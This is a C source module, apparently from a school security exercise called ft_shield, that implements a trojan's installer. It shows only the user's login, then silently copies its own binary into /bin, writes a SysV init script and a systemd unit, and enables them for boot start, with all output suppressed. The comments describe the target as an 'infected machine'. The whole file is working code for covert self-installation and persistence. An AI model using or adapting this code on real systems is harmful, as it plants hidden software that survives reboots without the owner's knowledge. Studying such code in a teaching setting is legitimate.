/*
** ==========================================================================
** ft_shield_install.c - Self-installation and boot persistence
** ==========================================================================
**
** This module handles the "trojan installation" phase:
**
**  1. Print the student's login on stdout (subject requirement).
**  2. Copy the binary to /bin/ft_shield (OS binaries folder).
**  3. Create a SysV init script (/etc/init.d/ft_shield).
**  4. Create a systemd service unit (/etc/systemd/system/ft_shield.service).
**  5. Enable the service for boot auto-start.
**  6. Kill any previously running daemon and start the new one.
**
** After installation, the user sees only their login name printed.
** Everything else happens silently in the background.
**
** SUBJECT QUOTE:
**   "When launching ft_shield, it will only show your login on the
**    standard output. NEVERTHELESS, in the background, it will have
**    made so much more."
*/

#include "ft_shield.h"

/* ======================================================================= */
/*  INIT SCRIPT CONTENT                                                     */
/* ======================================================================= */

/*
** SysV init script — enables `service ft_shield start|stop|status|restart`
**
** The subject example shows:
**   # service --status-all | grep ft_shield
**   [ + ] ft_shield
**
** This script provides that functionality.  The ### BEGIN INIT INFO block
** is required by update-rc.d for proper dependency ordering.
*/
static const char	*g_init_script =
	"#!/bin/sh\n"
	"### BEGIN INIT INFO\n"
	"# Provides:          ft_shield\n"
	"# Required-Start:    $network $remote_fs\n"
	"# Required-Stop:     $network $remote_fs\n"
	"# Default-Start:     2 3 4 5\n"
	"# Default-Stop:      0 1 6\n"
	"# Short-Description: ft_shield daemon\n"
	"# Description:       ft_shield background service\n"
	"### END INIT INFO\n"
	"\n"
	"DAEMON=/bin/ft_shield\n"
	"PIDFILE=/var/run/ft_shield.pid\n"
	"NAME=ft_shield\n"
	"\n"
	"case \"$1\" in\n"
	"  start)\n"
	"    if [ -f \"$PIDFILE\" ] && kill -0 `cat \"$PIDFILE\"` "
	"2>/dev/null; then\n"
	"      exit 0\n"
	"    fi\n"
	"    $DAEMON\n"
	"    ;;\n"
	"  stop)\n"
	"    if [ -f \"$PIDFILE\" ]; then\n"
	"      kill `cat \"$PIDFILE\"` 2>/dev/null\n"
	"      rm -f \"$PIDFILE\"\n"
	"    fi\n"
	"    ;;\n"
	"  status)\n"
	"    if [ -f \"$PIDFILE\" ] && kill -0 `cat \"$PIDFILE\"` "
	"2>/dev/null; then\n"
	"      echo \"$NAME is running (pid `cat $PIDFILE`)\"\n"
	"    else\n"
	"      echo \"$NAME is not running\"\n"
	"    fi\n"
	"    ;;\n"
	"  restart)\n"
	"    $0 stop\n"
	"    sleep 1\n"
	"    $0 start\n"
	"    ;;\n"
	"  *)\n"
	"    echo \"Usage: $0 {start|stop|status|restart}\"\n"
	"    exit 1\n"
	"    ;;\n"
	"esac\n"
	"exit 0\n";

/*
** systemd unit file — alternative for systems running systemd.
** Type=forking because the daemon double-forks into the background.
** PIDFile lets systemd track the correct process.
*/
static const char	*g_systemd_unit =
	"[Unit]\n"
	"Description=ft_shield\n"
	"After=network.target\n"
	"\n"
	"[Service]\n"
	"Type=forking\n"
	"ExecStart=/bin/ft_shield\n"
	"PIDFile=/run/ft_shield.pid\n"
	"Restart=on-failure\n"
	"RestartSec=5\n"
	"\n"
	"[Install]\n"
	"WantedBy=multi-user.target\n";

/* ======================================================================= */
/*  ft_shield_copy_self                                                     */
/* ======================================================================= */
/*
** Reads our own binary via /proc/self/exe and writes a copy to
** INSTALL_PATH (/bin/ft_shield).
**
** /proc/self/exe is a symlink maintained by the Linux kernel that
** always points to the executable file of the current process.
** This is a clean way to "clone" our binary without knowing our
** original path or embedding source code (though a quine approach
** would be the gold standard for the bonus).
**
** The copy is set to mode 0755 (rwxr-xr-x) — executable by all.
*/
int	ft_shield_copy_self(void)
{
	int		src_fd;
	int		dst_fd;
	char	buf[4096];
	ssize_t	n;

	/* Open our own binary for reading */
	src_fd = open("/proc/self/exe", O_RDONLY);
	if (src_fd < 0)
		return (-1);

	/* Create (or overwrite) the destination binary */
	dst_fd = open(INSTALL_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0755);
	if (dst_fd < 0)
	{
		close(src_fd);
		return (-1);
	}

	/* Copy in 4KB chunks until EOF */
	while ((n = read(src_fd, buf, sizeof(buf))) > 0)
	{
		if (write(dst_fd, buf, n) != n)
		{
			close(src_fd);
			close(dst_fd);
			return (-1);
		}
	}

	close(src_fd);
	close(dst_fd);

	/* Ensure executable permissions */
	chmod(INSTALL_PATH, 0755);
	return (0);
}

/* ======================================================================= */
/*  ft_shield_create_service                                                */
/* ======================================================================= */
/*
** Writes the SysV init script to /etc/init.d/ft_shield.
** Sets permissions to 0755 (executable).
**
** This provides:
**   service ft_shield start   — start daemon
**   service ft_shield stop    — stop daemon
**   service ft_shield status  — check if running
**   service ft_shield restart — restart daemon
*/
int	ft_shield_create_service(void)
{
	int	fd;

	fd = open(SERVICE_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0755);
	if (fd < 0)
		return (-1);

	write(fd, g_init_script, strlen(g_init_script));
	close(fd);
	chmod(SERVICE_PATH, 0755);
	return (0);
}

/* ======================================================================= */
/*  ft_shield_create_systemd_service                                        */
/* ======================================================================= */
/*
** Writes the systemd unit file to /etc/systemd/system/ft_shield.service.
** On systemd-based systems this is the preferred service management.
*/
int	ft_shield_create_systemd_service(void)
{
	int	fd;

	/* Ensure the systemd directory exists */
	mkdir("/etc/systemd", 0755);
	mkdir("/etc/systemd/system", 0755);

	fd = open(SYSTEMD_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0)
		return (-1);

	write(fd, g_systemd_unit, strlen(g_systemd_unit));
	close(fd);
	return (0);
}

/* ======================================================================= */
/*  ft_shield_enable_service                                                */
/* ======================================================================= */
/*
** Enables the service for automatic start on boot.
**
** For SysV:    update-rc.d ft_shield defaults
** For systemd: systemctl daemon-reload && systemctl enable ft_shield
**
** All commands redirect output to /dev/null — the subject requires
** NO visible messages on the infected machine.
*/
/*
** Helper: fork + exec a command with arguments, wait for completion.
** All output is silenced by redirecting fds to /dev/null in the child.
** This replaces system() which spawns /bin/sh — system() is considered
** too high-level and potentially unsafe for a low-level project.
*/
static void	ft_shield_exec_silent(const char *path, char *const argv[])
{
	pid_t	pid;
	int		devnull;

	pid = fork();
	if (pid < 0)
		return ;
	if (pid == 0)
	{
		/* Child: silence all output */
		devnull = open("/dev/null", O_RDWR);
		if (devnull >= 0)
		{
			dup2(devnull, STDIN_FILENO);
			dup2(devnull, STDOUT_FILENO);
			dup2(devnull, STDERR_FILENO);
			if (devnull > 2)
				close(devnull);
		}
		execv(path, argv);
		_exit(1);
	}
	waitpid(pid, NULL, 0);
}

int	ft_shield_enable_service(void)
{
	/* SysV: register in runlevels */
	if (access("/usr/sbin/update-rc.d", X_OK) == 0)
	{
		char *argv_rc[] = {
			"update-rc.d", "ft_shield", "defaults", NULL
		};
		ft_shield_exec_silent("/usr/sbin/update-rc.d", argv_rc);
	}

	/* systemd: reload units and enable */
	{
		const char	*ctl_path;

		ctl_path = NULL;
		if (access("/bin/systemctl", X_OK) == 0)
			ctl_path = "/bin/systemctl";
		else if (access("/usr/bin/systemctl", X_OK) == 0)
			ctl_path = "/usr/bin/systemctl";
		if (ctl_path)
		{
			char *argv_reload[] = {
				"systemctl", "daemon-reload", NULL
			};
			char *argv_enable[] = {
				"systemctl", "enable", "ft_shield", NULL
			};
			ft_shield_exec_silent(ctl_path, argv_reload);
			ft_shield_exec_silent(ctl_path, argv_enable);
		}
	}
	return (0);
}

/* ======================================================================= */
/*  ft_shield_stop_old_daemon                                               */
/* ======================================================================= */
/*
** If a previous daemon is running, kill it cleanly before starting
** a new instance.  Read PID from PID_FILE and send SIGTERM.
** Then remove the stale PID file.
**
** This is needed when re-running ./ft_shield on an already-installed system.
*/
static void	ft_shield_stop_old_daemon(void)
{
	int		fd;
	char	buf[32];
	int		old_pid;
	int		n;
	int		i;

	fd = open(PID_FILE, O_RDONLY);
	if (fd < 0)
		return ;
	memset(buf, 0, sizeof(buf));
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
	{
		unlink(PID_FILE);
		return ;
	}
	/* Parse PID manually — atoi is simple but we do it by hand */
	old_pid = 0;
	i = 0;
	while (i < n && buf[i] >= '0' && buf[i] <= '9')
	{
		old_pid = old_pid * 10 + (buf[i] - '0');
		i++;
	}
	if (old_pid > 0)
	{
		kill(old_pid, SIGTERM);
		/* Give the old daemon time to shut down */
		usleep(500000);
	}
	unlink(PID_FILE);
}

/* ======================================================================= */
/*  ft_shield_install                                                       */
/* ======================================================================= */
/*
** Main installer function — called when ./ft_shield is NOT at /bin/.
**
** FLOW (matches the subject example):
**   # ./ft_shield
**   wandre             ← login printed
**   # ls /bin/ft_shield
**   -rwxr-xr-x 1 root root ... /bin/ft_shield  ← binary installed
**   # service --status-all | grep ft_shield
**   [ + ] ft_shield    ← service running
**
** Everything after the login print is silent.
*/
int	ft_shield_install(void)
{
	char	*username;
	pid_t	pid;

	/* Step 1: Print student's login (REQUIRED by subject) */
	username = ft_shield_get_username();
	if (username)
	{
		write(STDOUT_FILENO, username, strlen(username));
		write(STDOUT_FILENO, "\n", 1);
		free(username);
	}

	/* Step 2: Copy ourselves to /bin/ft_shield */
	if (ft_shield_copy_self() < 0)
		return (-1);

	/* Step 3: Create service scripts for boot persistence */
	ft_shield_create_service();
	ft_shield_create_systemd_service();

	/* Step 4: Enable service for automatic boot start */
	ft_shield_enable_service();

	/* Step 5: Stop any previously running daemon */
	ft_shield_stop_old_daemon();

	/*
	** Step 6: Start the new daemon.
	**
	** Fork a child that exec's /bin/ft_shield.  That binary will
	** detect it's at INSTALL_PATH and enter daemon mode.
	** The daemon will double-fork internally, so the immediate
	** child exits quickly and our waitpid returns.
	*/
	pid = fork();
	if (pid < 0)
		return (-1);
	if (pid == 0)
	{
		/* Child: silence all output and exec the installed binary */
		int	devnull;

		devnull = open("/dev/null", O_RDWR);
		if (devnull >= 0)
		{
			dup2(devnull, STDIN_FILENO);
			dup2(devnull, STDOUT_FILENO);
			dup2(devnull, STDERR_FILENO);
			if (devnull > 2)
				close(devnull);
		}
		execl(INSTALL_PATH, INSTALL_PATH, NULL);
		_exit(1);
	}

	/* Parent: wait for the intermediate child to exit, then return */
	waitpid(pid, NULL, 0);
	return (0);
}
